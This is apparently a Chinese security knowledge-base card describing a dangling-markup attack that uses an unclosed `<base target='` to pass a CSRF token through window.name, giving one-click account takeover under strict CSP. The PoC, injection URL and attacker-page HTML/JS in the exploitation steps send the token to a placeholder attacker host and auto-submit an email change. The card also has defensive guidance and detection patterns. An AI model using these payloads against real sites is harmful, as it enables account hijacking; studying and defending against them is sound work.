---
id: web-generic-xss-csp-dangling-markup-base-target-window-name-csrf
title: 严格 CSP 下的悬挂标记攻击：<base target> 吞入 CSRF Token 经 window.name 传递实现单次点击 CSRF
type: scenario
domain: web
path: web/generic/xss
technique: csp-dangling-markup-base-target-window-name-csrf
aliases:
- 悬挂标记攻击
- dangling markup attack
- CSP 严格时窃取 CSRF Token
- base target window.name
- 悬挂标记吞入 CSRF
- 单次点击 CSRF
tags:
- xss
- csp
- csp-bypass
- dangling-markup
- csrf
- html-parser
- window-name
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V747
  verified_at: '2026-11-14T09:57:33+08:00'
  notes: 已对照原文并补读外链截图核对：button background 仅 DOM 吞入、不发起资源请求（Chrome 157 本地实测；table background 对照会加载），img 悬挂被 lab CSP img-src 'self' 拦截（原文网络面板仅预检头），实际利用链为 base target 吞入 CSRF→window.name→攻击者页自动提交，原文 test.html alert(window.name) 即证据。已修正原卡“button background 外带/绕过 CSP”的错误表述。未验证点：未在 lab 端到端复现改邮箱。全库惯例无 sources/source_url，原文无显式受影响版本。
---

## 一句话结论

反射点允许注入 HTML 但严格 CSP 禁止内联脚本时，可注入未闭合的 `<base target='` 把后续 HTML（含 CSRF token 的隐藏字段）吞进 `target` 属性值；受害者点击页面中注入的链接后，该值成为攻击者页面的 `window.name`，攻击者页面 JS 提取 token 并自动提交修改邮箱等敏感操作——全程不在目标站执行脚本。原文还演示了 `<button background='//attacker?` 的悬挂吞入与 `<img src='//attacker?` 外带尝试，但 `button background` 属性不会发起资源请求（本地实测），`img` 悬挂则被 lab 的 `img-src 'self'` 拦截；实际可用的外带路径是 base target → window.name。

## 原理

- **严格 CSP 挡住的只是脚本执行**：反射型注入点能闭合属性/标签产生任意 HTML，但 `script-src` 极严（lab 为 `default-src 'self'; object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none'`）时内联 `<script>`、事件处理器都被拦截，普通 XSS 弹窗失败。此时利用点转向 HTML 解析器本身的行为——不需要在目标站执行 JS。
- **悬挂标记（dangling markup）吞入数据**：注入 `"><base target='`（或 `<button background='`）用单引号开启属性值但不闭合，HTML 解析器会把后续整段 HTML（包括 `<input type="hidden" name="csrf" value="...">` 等）都当作该属性值的一部分，直到遇到下一个单引号。原文截图与本地浏览器解析均确认：DOM 中 `<base target="&quot; <input ... name=&quot;csrf&quot; value=&quot;...&quot;>">` 形式的吞入成立。
- **外带路径的选择（重要修正）**：直接让浏览器发起跨源资源请求的 img 悬挂会被 lab CSP 的 `img-src 'self'` 拦截——原文网络面板中该请求只显示预检头、被阻断。`<button background='//attacker?` 在 Chrome 中不会触发任何资源加载：本地用 Chrome 157 复测，闭合/未闭合的 `button background` 均无网络请求（仅发生 DOM 吞入），而对照的 `<table background>` 会加载；因此原文的 button 步骤只能证明「解析器把 token 吞进属性」，不能作为外带成功或「button 绕过 CSP」的依据。真正可用的外带载体是 `<base target>`：`target` 值不是资源 URL（`base-uri` 只约束 base 的 href，target-only 的 base 不受其限制——lab 的 CSP 含 `base-uri 'none'` 时原文仍利用成功），CSP 不对它设限。
- **`<base target>` 把数据塞进 window.name**：`<base target='xxx'>` 指定页面内所有链接的默认 target。注入 `<a href="http://attacker/test.html">Click me</a><base target='` 时，`target` 的值同样被悬挂吞入（含 CSRF token 片段）。受害者点击 Click me，浏览器以该 target 值作为窗口名打开攻击者页面；按 HTML 规范，target 名会成为新页面的 `window.name`。攻击者页面因此能在无同源关系、无目标站脚本执行的情况下读到 token。
- **一次点击完成 CSRF**：官方思路需两次点击（先带出 token，再手动提交）。把第二步和第三步合并：攻击者页面上放 POST 到 `/my-account/change-email` 的隐藏表单，JS 用正则从 `window.name` 中提取 `value="..."` 形式的 CSRF token 填入表单项并 `document.forms[0].submit()`；受害者点击一次「Click me」即完成「跳转 → 取 token → 自动提交」。
- **原文证据**：第二步攻击者页 `test.html` 用 `alert(window.name)` 弹出吞入的 `"><input ... name="csrf" value="...">` 片段（原文截图），说明 base target → window.name 的传递确实成立；随后用 Burp 生成的 CSRF 表单与该 token 完成改邮箱。
- **为何 token 拉取不依赖受害者已登录**：CSRF token 在受害者的会话页面 HTML 中，悬挂吞入由受害者的浏览器解析页面时完成；后续自动提交同样以受害者浏览器身份进行。

## 触发条件

- 目标站存在可注入 HTML 的反射点（如邮箱、搜索参数），引号/尖括号未被编码，但 CSP 严格限制内联脚本；lab 的 CSP 为 `default-src 'self'; object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none'`。
- 敏感操作（改邮箱、改密码等）依赖页面内 HTML 中的 CSRF token，且目标页面/操作没有额外的一次性校验或交互确认。
- 页面中注入的链接可被诱导点击（本链需受害者一次点击）；攻击者页面可读取 `window.name`（新窗口由该 target 名打开）。
- 不需要 CSP 未覆盖 button background——该属性本身不发起请求，不能作为外带条件。

## 利用步骤

1. **确认反射与 CSP**：`?email=1"><b>x</b>` 观察 HTML 是否逃逸成功；再看响应头 CSP 是否禁止内联脚本（有 XSS 触发点但弹窗被 CSP 拦截）。
2. **确认 token 位置**：查看修改邮箱表单的隐藏字段名（如 `csrf`）与页面中其后可能出现单引号的位置。
3. **验证悬挂吞入**：注入 `?email=1"><base target='`（或 `<button background='`），在 DevTools 中确认后续 `<input ... name="csrf" ...>` 被吞进属性值。注意：img 悬挂在 `img-src 'self'` 下请求会被 CSP 阻断，button background 不发起请求，二者都不能直接外带。
4. **base target 传递**：注入带链接与未闭合 base 的 payload：

```text
https://TARGET/my-account?email="><a href="http://ATTACKER/test.html">Click me</a><base target='
```

受害者点击 Click me 后打开 ATTACKER 页面，`window.name` 此时包含目标页悬挂吞入的 token（原文用 `alert(window.name)` 验证）。

5. **单次点击 CSRF**：攻击者页面放目标站修改邮箱的 POST 表单（email 改为攻击者邮箱），JS 从 `window.name` 提取 token 自动提交：

```html
<form action="https://TARGET/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.example" />
  <input type="hidden" name="csrf" value="" />
</form>
<script>
  var m = window.name.match(/value="([\w-]+)"/);
  if (m) { document.getElementsByName('csrf')[0].value = m[1]; document.forms[0].submit(); }
</script>
```

6. 页面可伪装成「加载中」等，受害者点击一次后邮箱被改，后续用邮箱找回密码接管账号。

## PoC

最小链条（一次点击的投递链）：

```text
https://TARGET/my-account?email=%22%3E%3Ca%20href=%22http://ATTACKER/test.html%22%3EClick%20me%3C/a%3E%3Cbase%20target=%27
```

解码后为 `<a href="http://ATTACKER/test.html">Click me</a><base target='`，其中 target 属性一直吞到页面后续的单引号，包含 CSRF token。

ATTACKER/test.html 验证窗口名：

```html
<script>alert(window.name);</script>
```

ATTACKER 页面自动提交：

```html
<form action="https://TARGET/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.example">
  <input type="hidden" name="csrf" value="">
</form>
<script>
  var m = window.name.match(/value="([\w-]+)"/);
  if (m) { document.getElementsByName('csrf')[0].value = m[1]; document.forms[0].submit(); }
</script>
```

## 变体与关联

- meta 版本悬空标记（提前闭合 title 吞掉 CSP meta 后直接执行脚本）见 `web-generic-xss-meta-csp-dangling-markup-bypass`；本卡是 HTTP 头 CSP 下不执行脚本的数据带出链。
- 邮件 href 中悬挂标记外带密码见 `web-generic-auth-host-header-dangling-markup-password`。
- XSS 场景下读取 token 发请求的经典 CSRF 链见 `web-generic-csrf-*` 相关卡；本卡的区别是全程不依赖在目标站执行 JS，改用 HTML 解析器吞入 + window.name 传递。
- 若 CSP 信任自身子域，可在子域找 XSS 并加载子域 JS，见 `web-generic-xss-csp-self-uploaded-js-same-origin-script`。
- 同类「悬挂标记把数据带进 URL」还可尝试 `<table background='//attacker?`（legacy 属性会加载，但仍受 img-src/default-src 约束）、`<meta http-equiv=refresh>` 导航（不受 default-src 约束）等载体，需按目标 CSP 逐项验证。

## 检测与防御

- 对所有反射参数做 HTML 实体编码（引号、尖括号必须编码），防止属性/标签逃逸；这是切断整条链的根因修复。对 canonical/email 等输入做格式白名单校验。
- CSP 用 `default-src 'none'` 兜底并显式允许必要资源类型；但要注意 `base-uri 'none'` 只限制 base 的 href，**不能阻止 target-only 的 `<base target='` 悬挂**，本 lab 即为例证；`form-action 'self'` 也只约束目标站自身页面的表单，不覆盖攻击者页面上的跨站表单。
- CSRF token 与会话绑定并在服务端校验，敏感操作（改邮箱/改密）加二次确认或当前密码校验；`SameSite=Lax/Strict` cookie 可阻断攻击者页面的跨站 POST 自动提交。
- 检测层面：WAF/日志中关注未闭合标签特征（`<base target='`、`<button background='//`、`<img src='//` 等）与响应中异常长的属性值；监控页面 HTML 中属性值包含 `name="csrf"` 等后续标记的异常。
